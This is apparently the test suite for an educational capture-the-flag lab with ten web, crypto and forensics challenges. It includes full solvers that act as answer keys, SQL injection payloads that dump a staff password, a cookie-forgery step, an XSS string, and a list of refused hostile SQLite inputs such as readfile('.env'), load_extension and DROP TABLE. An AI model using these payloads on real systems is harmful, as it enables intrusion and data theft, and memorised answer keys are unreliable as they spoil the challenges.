import { test } from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { crc32, inflateSync } from "node:zlib";
import type { Challenge, ChallengeContext } from "../lib/types.ts";
import { flagFor } from "../lib/derive.ts";
import { challenges, getChallenge, summarize } from "../lib/challenges/index.ts";

process.env.FLAG_SECRET = "challenge-tests-only-0123456789abcdef";

const PLAYERS = ["1", "2", "37", "4096", "b7c1f0de-0000-4000-8000-000000000001", "zoe"];
const WEEKS = ["2026-12-21", "2026-12-28", "2024-02-26"];
const FLAG = /FLAG\{[0-9a-f]{16}\}/;
const ORIGIN = "https://rekey.example.com";

function contextFor(slug: string, userId: string, week: string): ChallengeContext {
  const seed = { userId, slug, week };
  return { seed, flag: flagFor(seed) };
}

/** What a player can do: read the material and send requests to the lab. */
class Player {
  readonly material: string;
  readonly #challenge: Challenge;
  readonly #ctx: ChallengeContext;

  constructor(slug: string, userId = "1", week = WEEKS[0]) {
    const challenge = getChallenge(slug);
    assert.ok(challenge);
    this.#challenge = challenge;
    this.#ctx = contextFor(slug, userId, week);
    this.material = challenge.material?.(this.#ctx) ?? "";
  }

  async send(path: string, init?: RequestInit): Promise<Response> {
    assert.ok(this.#challenge.lab);
    return this.#challenge.lab.handle(new Request(ORIGIN + path, init), this.#ctx);
  }

  async post(path: string, fields: Record<string, string>): Promise<Response> {
    const body = new URLSearchParams(fields).toString();
    return this.send(path, {
      method: "POST",
      body,
      headers: {
        "Content-Type": "application/x-www-form-urlencoded",
        "Content-Length": String(Buffer.byteLength(body)),
      },
    });
  }
}

function findFlag(text: string): string {
  const match = FLAG.exec(text);
  assert.ok(match, `no flag in: ${text.slice(0, 500)}`);
  return match[0];
}

function unescapeHtml(text: string): string {
  return text
    .replaceAll("&lt;", "<")
    .replaceAll("&gt;", ">")
    .replaceAll("&quot;", '"')
    .replaceAll("&#39;", "'")
    .replaceAll("&amp;", "&");
}

function readPng(png: Buffer): { width: number; height: number; rows: Buffer } {
  assert.equal(png.subarray(0, 8).toString("hex"), "89504e470d0a1a0a");
  let at = 8;
  let header = Buffer.alloc(0);
  const data: Buffer[] = [];
  const types: string[] = [];
  while (at < png.length) {
    const length = png.readUInt32BE(at);
    const type = png.toString("latin1", at + 4, at + 8);
    const body = png.subarray(at + 8, at + 8 + length);
    assert.equal(png.readUInt32BE(at + 8 + length), crc32(png.subarray(at + 4, at + 8 + length)));
    if (type === "IHDR") header = Buffer.from(body);
    if (type === "IDAT") data.push(body);
    types.push(type);
    at += length + 12;
  }
  assert.equal(types.at(-1), "IEND");
  assert.deepEqual([...header.subarray(8)], [8, 2, 0, 0, 0]);
  const rows = inflateSync(Buffer.concat(data));
  const [width, height] = [header.readUInt32BE(0), header.readUInt32BE(4)];
  assert.equal(rows.length, height * (1 + width * 3));
  return { width, height, rows };
}

const solvers: Record<string, (player: Player) => Promise<string>> = {
  "view-source": async (p) => {
    const text = await (await p.send("/lab/view-source")).text();
    const comments = [...text.matchAll(/<!--([\s\S]*?)-->/g)].map((m) => m[1]).join("\n");
    assert.doesNotMatch(text.replace(/<!--[\s\S]*?-->/g, ""), FLAG);
    return findFlag(comments);
  },

  caesar: async (p) => {
    const found = new Set<string>();
    for (let shift = 1; shift < 26; shift++) {
      const text = p.material.replace(/[a-z]/gi, (c) => {
        const base = c <= "Z" ? 65 : 97;
        return String.fromCharCode(((c.charCodeAt(0) - base + shift) % 26) + base);
      });
      const match = /FLAG\{\w+\}/.exec(text);
      if (match) found.add(match[0]);
    }
    assert.equal(found.size, 1);
    return [...found][0];
  },

  "cookie-jar": async (p) => {
    const first = await p.send("/lab/cookie-jar");
    const cookie = first.headers.get("set-cookie") ?? "";
    assert.match(cookie, /^rekey_lab_role=/);
    assert.match(cookie, /Path=\/lab\/cookie-jar/);
    assert.doesNotMatch(cookie, /httponly/i);
    const value = cookie.slice(cookie.indexOf("=") + 1, cookie.indexOf(";"));
    const decoded = Buffer.from(value, "base64").toString();
    assert.equal(decoded, '{"role":"visitor"}');
    const forged = Buffer.from(decoded.replace("visitor", "staff")).toString("base64");
    const response = await p.send("/lab/cookie-jar", {
      headers: { Cookie: `session=abc; rekey_lab_role=${forged}` },
    });
    assert.equal(response.headers.get("set-cookie"), null);
    return findFlag(await response.text());
  },

  // Reads only the shape of the text, the way the hint suggests.
  layers: async (p) => {
    let text = p.material;
    for (let step = 0; step < 3; step++) {
      if (/^[=}]/.test(text)) text = [...text].reverse().join("");
      else if (/^[0-9a-f]+$/.test(text)) text = Buffer.from(text, "hex").toString();
      else text = Buffer.from(text, "base64").toString();
    }
    return findFlag(text);
  },

  receipts: async (p) => {
    const start = await p.send("/lab/receipts");
    assert.equal(start.status, 303);
    const location = start.headers.get("location") ?? "";
    const own = Number(/^\/lab\/receipts\?id=(\d+)$/.exec(location)?.[1]);
    assert.ok(own > 0);
    assert.match(await (await p.send(location)).text(), /<td>You<\/td>/);
    const flags: string[] = [];
    for (let id = own - 20; id <= own + 20; id++) {
      const response = await p.send(`/lab/receipts?id=${id}`);
      assert.equal(response.status, 200);
      const match = FLAG.exec(await response.text());
      if (match) flags.push(match[0]);
    }
    assert.equal(flags.length, 1);
    return flags[0];
  },

  "access-log": async (p) => {
    const response = await p.send("/lab/access-log");
    assert.match(response.headers.get("content-disposition") ?? "", /^attachment/);
    const log = await response.text();
    const pieces = [...log.matchAll(/part=(\d+)&of=(\d+)&data=(\S+)/g)];
    assert.equal(pieces.length, Number(pieces[0][2]));
    return pieces
      .sort((a, b) => Number(a[1]) - Number(b[1]))
      .map((m) => decodeURIComponent(m[3]))
      .join("");
  },

  "sql-login": async (p) => {
    const response = await p.post("/lab/sql-login", { username: "admin'--", password: "x" });
    return findFlag(await response.text());
  },

  xor: async (p) => {
    const data = Buffer.from(p.material, "hex");
    const known = Buffer.from("FLAG{");
    const key = known.map((byte, i) => byte ^ data[i]);
    assert.match(Buffer.from(key).toString(), /^[a-z]{5}$/);
    return findFlag(Buffer.from(data.map((byte, i) => byte ^ key[i % 5])).toString());
  },

  pixels: async (p) => {
    const response = await p.send("/lab/pixels");
    assert.equal(response.headers.get("content-type"), "image/png");
    assert.match(response.headers.get("content-disposition") ?? "", /^attachment/);
    const { width, height, rows } = readPng(Buffer.from(await response.arrayBuffer()));
    let text = "";
    let bits = "";
    for (let y = 0; y < height; y++) {
      const row = y * (1 + width * 3);
      assert.equal(rows[row], 0); // unfiltered, so the bytes are the colours
      for (let x = 0; x < width; x++) {
        bits += rows[row + 1 + x * 3] & 1;
        if (bits.length < 8) continue;
        const code = parseInt(bits, 2);
        if (code === 0) return text;
        text += String.fromCharCode(code);
        bits = "";
      }
    }
    throw new Error("no zero byte");
  },

  "reset-token": async (p) => {
    const line = /^(\S+Z) INFO .*email=(\S+)$/m.exec(p.material);
    assert.ok(line);
    const token = createHash("sha256")
      .update(`${line[2]}:${Date.parse(line[1]) / 1000}`)
      .digest("hex");
    return findFlag(await (await p.post("/lab/reset-token", { token })).text());
  },
};

test("the ten challenges are listed in order", () => {
  assert.deepEqual(
    challenges.map((c) => [c.slug, c.category, c.difficulty, c.points]),
    [
      ["view-source", "web", "easy", 50],
      ["caesar", "crypto", "easy", 50],
      ["cookie-jar", "web", "easy", 100],
      ["layers", "crypto", "easy", 100],
      ["receipts", "web", "medium", 150],
      ["access-log", "forensics", "medium", 150],
      ["sql-login", "web", "medium", 200],
      ["xor", "crypto", "medium", 200],
      ["pixels", "forensics", "hard", 250],
      ["reset-token", "code", "hard", 300],
    ],
  );
  assert.equal(getChallenge("nope"), undefined);
  assert.deepEqual(Object.keys(summarize(challenges[0])), ["slug", "title", "category", "difficulty", "points"]);
});

for (const challenge of challenges) {
  const { slug } = challenge;

  test(`${slug}: can be solved from what the player sees`, async () => {
    const seen = new Set<string>();
    for (const week of WEEKS) {
      for (const userId of PLAYERS) {
        const answer = await solvers[slug](new Player(slug, userId, week));
        assert.equal(answer, contextFor(slug, userId, week).flag);
        seen.add(answer);
      }
    }
    // Every player and every week has its own flag.
    assert.equal(seen.size, PLAYERS.length * WEEKS.length);
  });

  test(`${slug}: gives nothing away before it is solved`, async () => {
    for (const userId of PLAYERS) {
      const { flag } = contextFor(slug, userId, WEEKS[0]);
      const player = new Player(slug, userId);
      const secrets = [flag, flag.slice(5, -1)];
      const visible = [...challenge.brief, challenge.hint, challenge.lesson, player.material];
      if (challenge.lab && slug !== "view-source") {
        const response = await player.send(`/lab/${slug}`);
        visible.push(Buffer.from(await response.arrayBuffer()).toString("latin1"));
        visible.push(JSON.stringify([...response.headers]));
      }
      for (const text of visible) {
        for (const secret of secrets) assert.ok(!text.includes(secret));
      }
      for (const text of [...challenge.brief, challenge.hint, challenge.lesson]) {
        assert.doesNotMatch(text, FLAG);
        assert.doesNotMatch(text, /\u2014/);
      }
      assert.equal(new Player(slug, userId).material, player.material);
    }
  });

  if (challenge.lab) {
    test(`${slug}: sends the right headers`, async () => {
      const player = new Player(slug);
      let response = await player.send(`/lab/${slug}`);
      const location = response.headers.get("location");
      if (location) response = await player.send(location);
      assert.equal(response.status, 200);
      assert.equal(response.headers.get("cache-control"), "no-store");
      if (response.headers.get("content-disposition")) return;
      assert.equal(response.headers.get("content-type"), "text/html; charset=utf-8");
      assert.equal(
        response.headers.get("content-security-policy"),
        "default-src 'none'; style-src 'unsafe-inline'; form-action 'self'; frame-ancestors 'none'; base-uri 'none'",
      );
      assert.doesNotMatch(await response.text(), /<script/i);
    });
  }
}

test("cookie-jar: copes with broken cookies and keeps valid ones", async () => {
  const player = new Player("cookie-jar");
  const encode = (text: string) => Buffer.from(text).toString("base64");
  for (const value of ["", "%", "%E0%A4%A", "!!!", encode("null"), encode("[]"), encode('{"role":5}'), encode("{")]) {
    const response = await player.send("/lab/cookie-jar", { headers: { Cookie: `rekey_lab_role=${value}` } });
    assert.equal(response.status, 200);
    assert.ok(response.headers.get("set-cookie"));
    assert.doesNotMatch(await response.text(), FLAG);
  }
  const visitor = await player.send("/lab/cookie-jar", {
    headers: { Cookie: `rekey_lab_role=${encode('{"role":"visitor"}')}` },
  });
  assert.equal(visitor.headers.get("set-cookie"), null);
  // Some tools percent-encode the equals signs.
  const escaped = encodeURIComponent(encode('{"role":"staff"}'));
  const staff = await player.send("/lab/cookie-jar", { headers: { Cookie: `rekey_lab_role=${escaped}` } });
  assert.match(await staff.text(), FLAG);
});

test("access-log: 400 lines from documentation addresses in the week before", async () => {
  for (const week of WEEKS) {
    const log = await (await new Player("access-log", "1", week).send("/lab/access-log")).text();
    const lines = log.trimEnd().split("\n");
    assert.equal(lines.length, 400);
    let previous = 0;
    for (const line of lines) {
      const match = /^(192\.0\.2|198\.51\.100|203\.0\.113)\.(\d+) - - \[(\d\d)\/(\w{3})\/(\d{4}):(\S+) \+0000\] "/.exec(line);
      assert.ok(match, line);
      const time = Date.parse(`${match[3]} ${match[4]} ${match[5]} ${match[6]} UTC`);
      const monday = Date.parse(week);
      assert.ok(time < monday && time >= monday - 7 * 86_400_000, line);
      assert.ok(time >= previous);
      previous = time;
    }
  }
});

async function login(player: Player, username: string, password = "") {
  const started = performance.now();
  const response = await player.post("/lab/sql-login", { username, password });
  const text = unescapeHtml(await response.text());
  return { text, status: response.status, ms: performance.now() - started };
}

test("sql-login: behaves like a real vulnerable login", async () => {
  const player = new Player("sql-login");
  assert.match((await login(player, "admin", "admin")).text, /Wrong username or password/);
  assert.match((await login(player, "'")).text, /Database error: /);
  assert.match((await login(player, "' OR 1=1--")).text, /Logged in as mara/);
  assert.match((await login(player, "admin", "' OR username='admin")).text, FLAG);
  assert.match((await login(player, "' UNION SELECT 'admin','x'--")).text, FLAG);
  assert.match((await login(player, "' UNION SELECT sql,1 FROM sqlite_master--")).text, /Logged in as CREATE TABLE staff/);

  const dump = await login(player, "' UNION SELECT password,1 FROM staff WHERE role='admin'--");
  const password = /Logged in as ([0-9a-f]{24})\./.exec(dump.text)?.[1];
  assert.ok(password);
  assert.match((await login(player, "admin", password)).text, FLAG);
  assert.doesNotMatch((await login(new Player("sql-login", "2"), "admin", password)).text, FLAG);
});

test("sql-login: attacks on the server are refused or cheap", async () => {
  const player = new Player("sql-login");
  const denied = /Database error: (not authorized|no such|access to|.*prohibited)/;
  const tooBig = /refuses large joins and WITH/;
  const tooLong = /at most 64 characters/;
  const refused: [RegExp, string, string?][] = [
    [denied, "' UNION SELECT randomblob(999999999),1--"],
    [denied, "' UNION SELECT zeroblob(999999999),1--"],
    [denied, "' UNION SELECT load_extension('x'),1--"],
    [denied, "' UNION SELECT readfile('.env'),1--"],
    [denied, "' UNION SELECT writefile('x','y'),1--"],
    [denied, "' OR username LIKE '%'--"],
    [denied, "' UNION SELECT name,1 FROM pragma_function_list--"],
    [denied, "' UNION SELECT file,1 FROM pragma_database_list--"],
    [denied, "' UNION SELECT value,1 FROM json_each('[1]')--"],
    [denied, "' UNION SELECT 1,1 FROM dbstat--"],
    [tooBig, "'OR(WITH RECURSIVE a AS(SELECT 1 UNION ALL SELECT 1 FROM a)/*", "*/SELECT 1 FROM a)--"],
    [tooBig, "'OR(WITH a AS(SELECT 1 UNION SELECT 2)/*", "*/SELECT 1 FROM a,a,a,a,a,a,a,a,a,a)--"],
    [tooBig, "'OR(SELECT 1 FROM staff,staff,staff,staff,staff,staff/*", "*/,staff,staff,staff,staff,staff,staff,staff)--"],
    [tooBig, "'OR(SELECT 1 FROM staff JOIN staff JOIN staff JOIN staff/*", "*/join staff join staff join staff join staff)--"],
    [tooLong, "x".repeat(65)],
    [tooLong, "", "x".repeat(65)],
  ];
  for (const [reason, username, password] of refused) {
    const { text, ms } = await login(player, username, password);
    assert.match(text, reason, username);
    assert.doesNotMatch(text, FLAG);
    assert.ok(ms < 500, `${username} took ${ms} ms`);
  }

  // Stacked statements never run, and the largest joins still accepted are quick.
  const allowed: [string, string?][] = [
    ["'; ATTACH 'stolen.db' AS x--"],
    ["'; DROP TABLE staff--"],
    ["'; PRAGMA writable_schema=1--"],
    ["'OR(SELECT 1 FROM staff,staff,staff,staff,staff,staff/*", "*/WHERE 1>2)--"],
    ["'OR(SELECT 1 FROM staff a,staff b,staff c,staff d/*", "*/,staff e,staff f ORDER BY f.role||a.role||e.role)>2--"],
    ["'OR(SELECT 1 FROM staff a,staff b,staff c,staff d,staff e/*", "*/,staff f WHERE staff.role||a.role||f.role=e.role||b.role)--"],
    ["'OR role||(SELECT 1 FROM staff a,staff b,staff c,staff d/*", "*/,staff e,staff f WHERE staff.role||f.role=a.role||e.role)--"],
    ["'UNION SELECT a.role||b.role||c.role||d.role||e.role/*", "*/,1 FROM staff a,staff b,staff c,staff d,staff e--"],
  ];
  for (const [username, password] of allowed) {
    const { text, ms } = await login(player, username, password);
    assert.match(text, /Query that ran/, username);
    assert.doesNotMatch(text, /Database error/, username);
    assert.doesNotMatch(text, FLAG);
    assert.ok(ms < 500, `${username} took ${ms} ms`);
  }
  // Nothing carries over from one request to the next.
  assert.match((await login(player, "' OR 1=1--")).text, /Logged in as mara/);
});

test("input is escaped wherever a lab repeats it", async () => {
  const attack = `"><script>alert('x')</script><b a='`;
  const responses = [
    await new Player("sql-login").post("/lab/sql-login", { username: attack, password: attack }),
    await new Player("sql-login").post("/lab/sql-login", { username: `' UNION SELECT '<script>',1--`, password: "" }),
    await new Player("reset-token").post("/lab/reset-token", { token: attack }),
    await new Player("receipts").send(`/lab/receipts?id=${encodeURIComponent(attack)}`),
    await new Player("cookie-jar").send("/lab/cookie-jar", {
      headers: { Cookie: `rekey_lab_role=${Buffer.from(JSON.stringify({ role: attack })).toString("base64")}` },
    }),
  ];
  for (const response of responses) {
    const text = await response.text();
    assert.doesNotMatch(text, /<script|<b a/i);
    assert.match(text, /&lt;script&gt;/);
  }
});

test("receipts: unknown numbers are not found", async () => {
  const player = new Player("receipts");
  for (const id of ["", "0", "-1", "1e3", "99999999999", "999999"]) {
    assert.equal((await player.send(`/lab/receipts?id=${id}`)).status, 404);
  }
});

test("forms need a sensible Content-Length, and other labs only answer GET", async () => {
  for (const slug of ["sql-login", "reset-token"]) {
    const player = new Player(slug);
    const post = (headers: Record<string, string>) => player.send(`/lab/${slug}`, { method: "POST", body: "a=b", headers });
    assert.equal((await post({})).status, 411);
    assert.equal((await post({ "Content-Length": "nonsense" })).status, 411);
    assert.equal((await post({ "Content-Length": "4097" })).status, 413);
    assert.equal((await post({ "Content-Length": "3" })).ok, slug === "sql-login");
  }
  for (const slug of ["view-source", "cookie-jar", "receipts", "access-log", "pixels"]) {
    assert.equal((await new Player(slug).send(`/lab/${slug}`, { method: "POST" })).status, 405);
  }
});
